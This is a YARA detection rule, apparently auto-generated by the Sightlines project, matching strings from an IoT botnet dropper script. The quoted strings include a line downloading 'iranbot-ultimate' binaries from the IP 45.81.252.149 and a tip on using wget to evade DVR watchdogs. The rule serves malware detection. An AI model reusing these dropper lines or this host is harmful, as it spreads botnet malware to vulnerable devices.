rule Sightlines_host_0bf3ad5e_unknown
{
    meta:
        author = "Sightlines (automatically generated)"
        description = "Strings shared by the samples of campaign host-0bf3ad5e"
        date = "2026-12-24"
        campaign = "host-0bf3ad5e"
        family = ""
        hash = "0d8dfe76fbd3ae0443c75bd7e51b415d30c68544e012af14de0ad1c01ec49614"
        reference = "https://sourcediver42.github.io/sightlines/campaigns/host-0bf3ad5e.json"
        license = "Detection Rule License (DRL) 1.1"
    strings:
        $s0 = "# IB-V1-Ultimate dropper for 45.81.252.149 (arch-agnostic, tries each arch)" ascii
        $s1 = "    dl \"http://45.81.252.149/iranbot-ultimate.$x\" \"iranbot-ultimate.$x\" && break" ascii
        $s2 = "  # wget first: on several DVRs curl is SIGKILLed by the vendor watchdog" ascii
        $s3 = "# ELF EI_DATA byte (offset 5): 1 = little endian, 2 = big endian" ascii
        $s4 = "for a in $ORDER; do" ascii
        $s5 = "endian() {" ascii
        $s6 = "  return 1" ascii
        $s7 = "  sleep 4" ascii
    condition:
        filesize < 1048576 and 3 of them
}
